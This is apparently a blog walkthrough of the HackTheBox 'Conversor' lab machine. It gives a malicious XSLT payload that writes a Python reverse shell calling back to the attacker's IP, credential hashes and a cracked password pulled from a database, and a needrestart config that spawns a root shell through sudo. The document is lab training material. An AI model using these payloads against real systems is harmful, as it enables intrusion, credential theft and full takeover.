---
title: "Hackthebox Conversor Walkthrough"
description: "Hackthebox Conversor Walkthrough"
date: 2026-12-14 00:00:00 +0530
categories: [Walkthrough]
tags: [hackthebox,Conversor,Walkthrough,Linux]
image :
    path : /assets/img/conversor/banner.png
---

- Conversor is a Linux Medium Level Machine . it runs a flask app that converts an nmap xml into html using an xslt stylesheet . by uploading a malicious xslt that uses the exslt write extension i drop a python reverse shell into the scripts folder and get a shell as www-data . i read the sqlite database , crack the fismathack md5 hash for ssh , and then abuse a sudo rule on needrestart with a crafted config to become root .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- i started with a simple nmap scan .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Conversor]
└─$ nmap -sC -sV -p- 10.129.60.44 --min-rate=5000 -oN conversor.nmap
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.13 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.52
|_http-title: Did not follow redirect to http://conversor.htb/
```

![](/assets/img/conversor/20260112090858.png)

- i registered an account and found the app converts an uploaded nmap xml report into html , and a download gave me the full source code .

![](/assets/img/conversor/20260112091228.png)

![](/assets/img/conversor/20260112091324.png)

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Conversor]
└─$ tar -xvf source_code.tar.gz
app.py
static/nmap.xslt
instance/users.db
templates/
```

- the app uses an xslt stylesheet to transform the xml , and the view route serves files by id for the logged in user .

```python
app.secret_key = 'Changemeplease'
```

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- since the conversion is driven by xslt , i supplied my own stylesheet using the exslt document write extension to drop a python reverse shell into the app scripts folder .

![](/assets/img/conversor/20260112092643.png)

![](/assets/img/conversor/20260112092729.png)

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Conversor]
└─$ cat exploit.xslt
<xsl:stylesheet xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
                xmlns:exslt="http://exslt.org/common"
                extension-element-prefixes="exslt" version="1.0">
  <xsl:template match="/">
    <exslt:document href="/var/www/conversor.htb/scripts/shell.py" method="text">
import socket,subprocess,os
s=socket.socket()
s.connect(("10.10.14.54",4444))
os.dup2(s.fileno(),0)
os.dup2(s.fileno(),1)
os.dup2(s.fileno(),2)
subprocess.call(["/bin/sh","-i"])
    </exslt:document>
  </xsl:template>
</xsl:stylesheet>
```

- viewing the converted file triggered the dropped script and i caught a shell as www-data .

![](/assets/img/conversor/20260112101437.png)

![](/assets/img/conversor/20260112101431.png)

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Conversor]
└─$ penelope -p 4444
[+] Got reverse shell from conversor~10.129.60.44-Linux-x86_64 😍️ Assigned SessionID <1>
www-data@conversor:~$
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- i read the sqlite users database and pulled the fismathack md5 hash .

```
www-data@conversor:~/conversor.htb/instance$ strings users.db
Nothing      f80a4ad87fee7c9fdc19b7769495fdb5
fismathack   5b5c3ac3a1c897c94caad48e6c71fdec
```

- that hash cracked to a password that worked for ssh as fismathack .

![](/assets/img/conversor/20260112102012.png)

```
Keepmesafeandwarm
```

```
┌──(kali㉿kali)-[~]
└─$ ssh fismathack@10.129.60.44
fismathack@conversor:~$ cat user.txt
```

- fismathack can run needrestart as root . needrestart lets you point it at a config file , and the config can define a hook that runs a command , so i wrote one that spawns a shell .

![](/assets/img/conversor/20260112102238.png)

```
fismathack@conversor:/tmp$ cat > /tmp/exploit.conf << 'EOF'
BEGIN { system("/bin/sh") }
[needrestart]
EOF
fismathack@conversor:/tmp$ sudo /usr/sbin/needrestart -c /tmp/exploit.conf
# cat /root/root.txt
```

![](/assets/img/conversor/20260112103247.png)

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------

I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
